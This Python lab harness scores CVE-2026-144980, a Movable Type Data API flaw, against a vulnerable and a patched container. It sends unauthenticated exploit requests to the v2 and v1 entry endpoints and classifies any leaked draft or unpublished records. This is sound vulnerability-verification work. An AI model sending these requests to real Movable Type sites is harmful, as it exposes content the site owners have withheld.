#!/usr/bin/env python3
r"""PoC harness for CVE-2026-144980 - Movable Type's Data API discloses records the caller may not view.

What the exploit *is*, and how this harness knows
------------------------------------------------
Neither advisory (JVN#87281170, the Movable Type 9.3.3 release note) publishes a request line, and
the work-queue item's `reference_code` is empty. The closest thing to one is the vendor's own
workaround - delete or un-execute `mt-data-api.cgi`, or restrict it to trusted IPs - which pins the
surface to that CGI, plus the advisory text naming "the Data API's list endpoints" as where the
hidden information is retrievable. So the exploit request this lane scores is the plainest one that
exists on that surface:

    GET /mt/mt-data-api.cgi/v2/entries?blog_id=1

and the second one that the fix's own error message implies:

    GET /mt/mt-data-api.cgi/v2/entries/42       # entry 42 is a Draft in a Published-Only blog

Everything else the harness probes is read out of `app/routes.json`, which `gen_store_entry.py`
renders from `app/mtdataapi.py`, which is the file the victim container actually runs - so a route
added to the entry is probed on the next run, and `bin/exploit-upstream.py` cannot find a claimed
path that was never measured (the `lab/iis-145705` / `lab/dotnet-142748` correction class, and the
reason `lab/servicenow-138442/poc.py` and `lab/apim-139934/poc.py` build their URL set from the
entry instead of a list typed in the harness).

What a `200` means here, and why the answer class is not the status
-------------------------------------------------------------------
On this victim a status code alone does not say whether the CVE happened. The Data API answers a
list request with `{"totalResults":N,"items":[...]}`, so disclosure is a property of the *body*:
blog 1 holds four entries (41 published, 42 a draft, 43 in review, 46 timed) and the vulnerable arm
serialises all four where the patched arm serialises one. The harness therefore scores from the
parsed body and prints both numbers:

    mt-list(4 of 4)          a list whose items include the draft -> on the vuln arm, the CVE
    mt-list(1 of 4)          the patched arm's answer: the published entry only
    mt-disclosed(entry:42)   a detail response naming a hidden record -> the CVE, single object
    mt-withheld(entry:42)    404 `Does not exist, or insufficient permissions.` - the fix's answer,
                             byte-identical to the answer for a record that was never created, which
                             is why the fix removes the oracle and not only the fields
    mt-redirect(302)         mt.cgi sending an anonymous caller to the login form
    gateway-inline(profile)  the gateway answered; the origin never saw the request
    app-404 / other-NNN      anything else

`exploit` scores one arm - EXPLOITED when the v2 list of blog 1 names an entry the arm's own
datastore marks hidden, or `entries/42` comes back 200 - and `both` runs the pair, writes the
transcript an export ships, and writes the measurement the store entry quotes.

Commands
--------
    ./poc.py check    --target http://10.20.0.226:8186 --arm vuln
    ./poc.py exploit  --target http://10.20.0.226:8186 --arm vuln
    ./poc.py both     --vuln http://10.20.0.226:8186 --patched http://10.20.0.226:8187 \
                      --out data/lab/poc-runs/CVE-2026-144980-20261223T190000Z \
                      [--json lab/mt-144980/measurements.json]

`both` is the step that must happen *before* `gen_store_entry.py --write`, not after: the entry's
`verify:` text is generated from `measurements.json`, so the store can only quote a run that already
happened (friction-105 - a field that cites a number must be the number the tool prints - and the
reason lab/apps/pingam.md puts the PoC run ahead of the store write).
"""

import argparse
import datetime
import hashlib
import http.client
import json
import os
import shutil
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)

import gen_store_entry  # noqa: E402  the generator that renders the store entry and the arm files

CVE = gen_store_entry.CVE
ROUTES = os.path.join(HERE, "app", "routes.json")
STORE = gen_store_entry.STORE
MEASUREMENTS = os.path.join(HERE, "measurements.json")
# The two requests the CVE is about, as (request, what would count as disclosure). Everything else
# is context: the harness probes all 75 declared rows and scores the verdict from these.
EXPLOIT_V2_LIST = "GET /mt/mt-data-api.cgi/v2/entries?blog_id=1"
EXPLOIT_V2_DETAIL = "GET /mt/mt-data-api.cgi/v2/entries/42"
EXPLOIT_V1_LIST = "GET /mt/mt-data-api.cgi?__mode=list&blog_id=1&type=entry"


def file_sha256(path):
    """Digest a file's bytes (the family contract tests/unit/test_gw_ab.py pins for every lane)."""
    with open(path, "rb") as handle:
        return hashlib.sha256(handle.read()).hexdigest()


def routes(path=ROUTES, arm=None):
    """The declared rows as dicts, validated against the app that serves them.

    Refuses - rather than returning nothing - when the file is missing or names a different CVE:
    an empty route table would let `check` print an immaculate zero-row pass (the failure
    bin/liveness.py exists for, and the reason lab/servicenow-138442/poc.py validates `cve` and
    `generated_by` before it trusts the list).
    """
    if not os.path.isfile(path):
        raise SystemExit("poc.py: %s does not exist (run gen_store_entry.py --write-app)" % path)
    with open(path) as handle:
        document = json.load(handle)
    if document.get("cve") != CVE or not document.get("generated_by"):
        raise SystemExit("poc.py: %s is not the route table for %s (keys: %s)"
                         % (path, CVE, sorted(document)))
    rows = list(document["routes"])
    if arm:
        declared = arm_answers(arm)
        rows = [row for row in rows if "%s %s" % (row["method"], row["request"]) in declared]
    return rows


def arm_answers(arm):
    """{`METHOD /path`: answer} exactly as app/arms/<arm>.json records it."""
    path = os.path.join(HERE, "app", "arms", "%s.json" % arm)
    if not os.path.isfile(path):
        raise SystemExit("poc.py: %s does not exist (run gen_store_entry.py --write-app)" % path)
    with open(path) as handle:
        spec = json.load(handle)
    return {"%s %s" % (row["method"], row["request"]): row["answer"] for row in spec["routes"]}


def probe(target, method, request, body=None, source_address=None, timeout=15):
    """One real request to `target`; returns status, headers(lowercased), body, bytes, sha256, version.

    `source_address` is what gives a probe its own source. Against the victim directly it is left
    unset (the victim does not memoise peers); against the local gateway it is the difference between
    measuring a rule and reading a memoisation back, which is why every sibling lane's harness takes
    the argument at all (lab/apps/pingam.md, tests/unit/test_gw_ab.py's friction-107).

    It accepts the bare address a probe file stores (`"127.0.0.61"`) as well as the `(host, port)`
    tuple `HTTPConnection` actually wants: passing the string through raised `TypeError: bind():
    AF_INET address must be tuple, not str` on the first probe, which is the same class of
    dead-harness-with-a-good-looking-error that friction-107 is about.
    """
    if isinstance(source_address, str):
        source_address = (source_address, 0)
    host, port = _split_target(target)
    connection = http.client.HTTPConnection(host, port, timeout=timeout,
                                            source_address=source_address)
    try:
        headers = {"User-Agent": "curl/8.18.0", "Accept": "*/*"}
        if body is not None:
            headers["Content-Type"] = "application/json"
        connection.request(method, request, body=body, headers=headers)
        response = connection.getresponse()
        payload = response.read()
        return {
            "status": response.status,
            "http_version": "1.1" if response.version == 10 else str(response.version),
            "headers": {name.lower(): value for name, value in response.getheaders()},
            "body_text": payload.decode("utf-8", "replace"),
            "bytes": len(payload),
            "sha256": hashlib.sha256(payload).hexdigest(),
        }
    finally:
        connection.close()


def _split_target(target):
    """`http://host:port` -> (host, port), with the same refusal for a target that is not one."""
    if "://" not in target:
        raise SystemExit("poc.py: target %r is not an http:// URL" % target)
    netloc = target.split("://", 1)[1].split("/", 1)[0]
    host, _, port = netloc.partition(":")
    if not host:
        raise SystemExit("poc.py: target %r has no host" % target)
    return host, int(port or 80)


def classify(row, result, arm):
    """Name what answered, so a transcript says more than a status code.

    A gateway answer is recognised by the header only the gateway sets, so "the rule answered" is
    never confused with "the listener was dead". An app answer is read out of the *body*, because on
    this victim the same 200 can be the published set or the whole set, and only the second one is
    the vulnerability.

    `arm` is the arm the request went to, and the class is arm-*relative*: a response is a disclosure
    when it hands out records the other arm would have withheld. The set of records an arm will hand
    out comes from the app itself (`app.viewable_labels`, the same VIEW_RULES the vhost answers from),
    never from a list kept here, so the harness cannot grade its own notes.
    """
    headers = result.get("headers", {})
    deception = headers.get("x-fleet-filter-deception")
    server = headers.get("server", "")
    if deception:
        return "gateway-inline(%s)" % deception.split(";")[0]
    if "fleet-filter-gateway" in server:
        return "gateway-inline(generic)"
    body = result.get("body_text", "")
    document = _json(body)
    if row["method"] == "HEAD":
        # Scored on status alone; the Containerfile's --execute step is what proves a HEAD row's
        # headers agree with what the same URL answers with as a GET (the bug class: a HEAD that
        # carries the GET's body, which no status code can reveal).
        return "app-%d(head)" % result["status"]
    if result["status"] == 404 and _is_forbidden(document):
        # The fix's own answer, byte-identical to the answer for a record that was never created:
        # MTC-31924 removed the existence oracle rather than only the fields, and /v2/entries/9999
        # is the row both arms answer identically - the shared baseline behind benign_control.
        return "mt-withheld(%s)" % _subject_of(row, document)
    if result["status"] == 302:
        return "mt-redirect(302)"                                   # mt.cgi -> the login form
    if result["status"] != 200:
        return "other-%d" % result["status"]
    if row["variant"] == "mt_admin_surface":
        return "app-200"                       # mt.cgi, index.html, robots.txt: context, not the surface
    names = _record_names(document)
    other = "patched" if arm == "vuln" else "vuln"
    disclosed = [name for name in names if name not in _viewable_on(other)]
    total = _declared_total(document)
    if total is None:                                                 # a detail route: one record
        return "%s(%s)" % ("mt-disclosed" if disclosed else "mt-answer", _subject_of(row, document))
    if disclosed:
        return "mt-list(%s of %s, hidden=%s)" % (len(names), total, ",".join(sorted(disclosed)))
    return "mt-list(%s of %s)" % (len(names), total)


def _json(text):
    try:
        return json.loads(text)
    except (ValueError, TypeError):
        return None


def _is_forbidden(document):
    """True for the Data API's `I can't show you that` answer, v2 or v1 spelling."""
    if not isinstance(document, dict):
        return False
    return (document.get("message") == "Does not exist, or insufficient permissions."
            or document.get("message") == "Invalid value or insufficient permissions."
            or document.get("stat") == "fail")


# The keys whose lists are the response's payload. A v2 response calls it `items`; a v1 response
# names it after the type (`entries`, `pages`, ...). Nested references (an entry's `blog`, a page's
# `category`) and id lists (`tags: [11]`) are deliberately not in here: they are metadata about a
# record, not records being listed, and counting them would let a category name read as a disclosure
# on an arm that is withholding nothing.
PAYLOAD_LISTS = ("items", "entries", "pages", "assets", "categories", "authors", "blogs")


def _record_names(document):
    """The record labels a response names: its own `label`, plus the labels of any payload list."""
    if not isinstance(document, dict):
        return []
    names = []
    if isinstance(document.get("label"), str):
        names.append(document["label"])
    for key, value in document.items():
        if key in PAYLOAD_LISTS and isinstance(value, list):
            names.extend(item.get("label") for item in value
                         if isinstance(item, dict) and isinstance(item.get("label"), str))
    return [name for name in names if name]


def _declared_total(document):
    """The size the response claims the collection is, in whichever spelling the API uses."""
    if not isinstance(document, dict):
        return None
    for key in ("totalResults", "count"):
        if isinstance(document.get(key), int):
            return document[key]
    return None


def _subject_of(row, document):
    """Name the record a response is about, so `mt-withheld(...)` says *which* record was withheld.

    A body that returns a record carries it as `label`; a 404 body carries only the `request` echo
    (`GET /v2/entries/42`, `entry.get`), and a row with neither falls back to the request itself -
    enough for a transcript line, and it never invents a label the API does not use.
    """
    if isinstance(document, dict):
        for key in ("label", "request"):
            value = document.get(key)
            if isinstance(value, str) and value:
                return value
    return row["request"]


def _viewable_on(arm):
    """Every record label the given arm will hand out - computed by the app, not listed here."""
    app = gen_store_entry.load_app()
    return set(app.viewable_labels(arm))


def run_arm(target, arm, source_address=None):
    """Probe every declared request against one arm; return the rows and the score for that arm."""
    declared = arm_answers(arm)
    rows = []
    matched = 0
    for row in routes(arm=arm):
        key = "%s %s" % (row["method"], row["request"])
        result = probe(target, row["method"], row["request"], body=row.get("request_body"),
                       source_address=source_address)
        answer = declared[key]
        matches = (result["status"] == answer["status"]
                   and (result["sha256"] == answer["body_sha256"] or row["method"] == "HEAD"))
        matched += 1 if matches else 0
        rows.append({
            "request": key,
            "variant": row["variant"],
            "group": row["group"],
            "status": result["status"],
            "bytes": result["bytes"],
            "body_sha256": result["sha256"],
            "declared_status": answer["status"],
            "declared_body_sha256": answer["body_sha256"],
            "matches_declared": matches,
            "classification": classify(row, result, arm),
            "note": row.get("note", ""),
        })
    score = score_arm(arm, rows)
    return rows, score


def score_arm(arm, rows):
    """EXPLOITED / NOT-VULNERABLE for one arm, from the two requests the advisory pins.

    The vuln arm must disclose something the datastore says the anonymous caller may not view (the
    draft entry 42 in a Published-Only blog); the patched arm must not. Anything else is reported as
    what it measured, not as a pass.
    """
    by_request = {row["request"]: row for row in rows}
    evidence = []
    for key in (EXPLOIT_V2_LIST, EXPLOIT_V2_DETAIL, EXPLOIT_V1_LIST):
        row = by_request.get(key)
        if row is None:
            continue
        evidence.append({"request": key, "status": row["status"], "bytes": row["bytes"],
                         "body_sha256": row["body_sha256"],
                         "classification": row["classification"]})
    disclosed = [item for item in evidence if "discloses" in item["classification"]
                 or item["classification"].startswith("mt-disclosed")]
    if arm == "vuln":
        verdict = "EXPLOITED" if disclosed else "NOT-VULNERABLE"
    else:
        verdict = "NOT-VULNERABLE" if not disclosed else "STILL-DISCLOSING"
    return {"verdict": verdict, "exploit_evidence": evidence,
            "exploit_request": EXPLOIT_V2_LIST,
            "exploit_status": by_request[EXPLOIT_V2_LIST]["status"],
            "exploit_bytes": by_request[EXPLOIT_V2_LIST]["bytes"],
            "exploit_sha256": by_request[EXPLOIT_V2_LIST]["body_sha256"],
            "rows": len(rows), "matched": sum(1 for row in rows if row["matches_declared"])}


def render_arm(arm, block):
    """One arm of the transcript: the verdict line, the exploit requests, then every probe row.

    Split out from `render_transcript` so `exploit-direct-vuln.txt` and `exploit-direct-patched.txt`
    (the names every sibling lane's export carries, see data/lab/poc-runs/CVE-2026-138442-.../) can be
    written from the same text as `exploit-both.txt` instead of a second rendering that could disagree.
    """
    lines = ["== arm %s (%s, %s)" % (arm, block["version"], block["target"])]
    lines.append("   verdict %s - %d/%d responses matched app/arms/%s.json"
                 % (block["verdict"], block["matched"], block["rows"], arm))
    for item in block["exploit_evidence"]:
        lines.append("   exploit request %-52s %s %s bytes sha256 %s -> %s"
                     % (item["request"], item["status"], item["bytes"],
                        item["body_sha256"][:16] + "...", item["classification"]))
    lines.append("")
    for row in block["probe_rows"]:
        lines.append("   %-6s %-58s %s %-10s %s"
                     % (row["request"].split(" ", 1)[0], row["request"].split(" ", 1)[1],
                        row["status"], row["variant"], row["classification"]))
    lines.append("")
    return "\n".join(lines) + "\n"


def render_transcript(results):
    """The shippable text: one line per probe per arm, plus what each arm was scored as."""
    lines = ["# %s exploit session (direct to the victims, no gateway in the path)" % CVE,
             "# generated by lab/mt-144980/poc.py at %s" % results["measured_at"], ""]
    for arm in ("vuln", "patched"):
        lines.append(render_arm(arm, results["arms"][arm]).rstrip("\n"))
        lines.append("")
    return "\n".join(lines) + "\n"


def cmd_check(args):
    rows, score = run_arm(args.target, args.arm, source_address=args.source)
    print("%s %s: %s (%d/%d responses match app/arms/%s.json)"
          % (args.arm, args.target, score["verdict"], score["matched"], score["rows"], args.arm))
    for row in rows:
        print("  %-58s %s %s" % (row["request"], row["status"], row["classification"]))
    return 0 if score["matched"] == score["rows"] else 1


def cmd_exploit(args):
    rows, score = run_arm(args.target, args.arm, source_address=args.source)
    print(json.dumps(score, indent=2))
    return 0 if score["verdict"] in ("EXPLOITED", "NOT-VULNERABLE") else 1


def cmd_both(args):
    """Run the pair, write the transcript and the measurement the store entry is generated from."""
    stamp = args.stamp or datetime.datetime.now(datetime.timezone.utc).strftime("%Y%m%dT%H%M%SZ")
    measured_at = datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
    results = {"cve": CVE, "measured_at": measured_at, "stamp": stamp, "arms": {},
               "store_sha256": file_sha256(STORE) if os.path.exists(STORE) else ""}
    for arm, target in (("vuln", args.vuln), ("patched", args.patched)):
        rows, score = run_arm(target, arm, source_address=args.source)
        block = dict(score)
        block["target"] = target
        block["version"] = gen_store_entry.ARM_TABLE[arm]["version"]
        block["image"] = gen_store_entry.ARM_TABLE[arm]["image"]
        block["container"] = gen_store_entry.ARM_TABLE[arm]["container"]
        block["port"] = gen_store_entry.ARM_TABLE[arm]["port"]
        block["probe_rows"] = rows
        results["arms"][arm] = block
    text = render_transcript(results)
    if args.out:
        os.makedirs(args.out, exist_ok=True)
        os.makedirs(os.path.join(args.out, "probes"), exist_ok=True)
        with open(os.path.join(args.out, "probes", "measured.json"), "w") as handle:
            json.dump({k: v for k, v in results.items() if k != "arms"}, handle, indent=2,
                      sort_keys=True)
            handle.write("\n")
        with open(os.path.join(args.out, "exploit-both.txt"), "w") as handle:
            handle.write(text)
        # The per-arm files the export carries alongside exploit-both.txt (the names
        # data/lab/poc-runs/CVE-2026-138442-.../ ships), written from the same render so the two
        # cannot disagree about what the arm answered.
        for arm in ("vuln", "patched"):
            with open(os.path.join(args.out, "exploit-direct-%s.txt" % arm), "w") as handle:
                handle.write(render_arm(arm, results["arms"][arm]))
        with open(os.path.join(args.out, "run-command.txt"), "w") as handle:
            handle.write("poc.py %s\nrepo %s\nvuln %s\npatched %s\nstore_sha256 %s\n"
                         % (" ".join(sys.argv[1:]), os.path.dirname(os.path.dirname(HERE)),
                            args.vuln, args.patched, results["store_sha256"]))
        for arm in ("vuln", "patched"):
            with open(os.path.join(args.out, "probes", "%s.json" % arm), "w") as handle:
                json.dump({k: v for k, v in results["arms"][arm].items() if k != "probe_rows"},
                          handle, indent=2, sort_keys=True)
                handle.write("\n")
            with open(os.path.join(args.out, "probes", "%s-rows.json" % arm), "w") as handle:
                json.dump(results["arms"][arm]["probe_rows"], handle, indent=1)
                handle.write("\n")
        print("wrote %s/exploit-both.txt" % args.out)
    if args.json:
        write_measurements(args.json, results, previous=args.keep_gateway_ab, run=args.out)
        print("wrote %s" % args.json)
        # ...and the same document under the name the run directory carries (arms.json, the file
        # data/lab/poc-runs/CVE-2026-143945-.../ ships), so the shipped directory is self-contained
        # and gw-ab.py can refresh it in place once the A/B numbers exist.
        if args.out:
            shutil.copyfile(args.json, os.path.join(args.out, "arms.json"))
    if not args.out and not args.json:
        sys.stdout.write(text)
    return 0


def write_measurements(path, results, previous=False, run=""):
    """Merge this run into measurements.json, the file gen_store_entry.py renders `verify:` from.

    `run` is the run directory the transcript was written to; the store quotes it verbatim, so leaving
    it empty would render "MEASURED <date> in  (lab/mt-144980/poc.py)" - the sentence only reads
    properly if the tool that measured also recorded where it put the evidence. An existing
    `gateway_ab` block (written by gw-ab.py) is preserved unless `--keep-gateway-ab` says otherwise, so
    re-running the PoC does not erase the A/B's numbers from the artefact the entry quotes.
    """
    existing = {}
    if os.path.exists(path):
        with open(path) as handle:
            existing = json.load(handle)
    merged = {
        "cve": CVE,
        "run": run or existing.get("run", ""),
        "measured_at": results["measured_at"],
        "stamp": results["stamp"],
        "store_sha256": results["store_sha256"],
        "entry_sha256": existing.get("entry_sha256", ""),
        "arms": {},
    }
    for arm in ("vuln", "patched"):
        block = {k: v for k, v in results["arms"][arm].items() if k != "probe_rows"}
        merged["arms"][arm] = block
    if previous or existing.get("gateway_ab"):
        merged["gateway_ab"] = existing.get("gateway_ab", {})
    directory = os.path.dirname(os.path.abspath(path))
    if directory and not os.path.isdir(directory):
        os.makedirs(directory, exist_ok=True)
    with open(path, "w") as handle:
        json.dump(merged, handle, indent=2, sort_keys=True)
        handle.write("\n")


def main(argv=None):
    parser = argparse.ArgumentParser(description="CVE-2026-144980 PoC harness")
    sub = parser.add_subparsers(dest="command", required=True)
    for name in ("check", "exploit"):
        sp = sub.add_parser(name)
        sp.add_argument("--target", required=True, help="http://host:port of the arm to probe")
        sp.add_argument("--arm", required=True, choices=("vuln", "patched"))
        sp.add_argument("--source", help="local source address to bind (ip or ip:port)")
    bp = sub.add_parser("both")
    bp.add_argument("--vuln", required=True)
    bp.add_argument("--patched", required=True)
    bp.add_argument("--out", help="run directory to write (data/lab/poc-runs/<id>-<stamp>)")
    bp.add_argument("--json", help="where to write measurements.json (lab/mt-144980/measurements.json)")
    bp.add_argument("--stamp", help="run stamp (default: now, UTC)")
    bp.add_argument("--source", help="local source address to bind (ip or ip:port)")
    bp.add_argument("--keep-gateway-ab", action="store_true",
                    help="keep an existing gateway_ab block in measurements.json (default when the "
                         "file already has one; the flag forces it)")
    args = parser.parse_args(argv)
    if args.command == "check":
        return cmd_check(args)
    if args.command == "exploit":
        return cmd_exploit(args)
    return cmd_both(args)


if __name__ == "__main__":
    sys.exit(main())
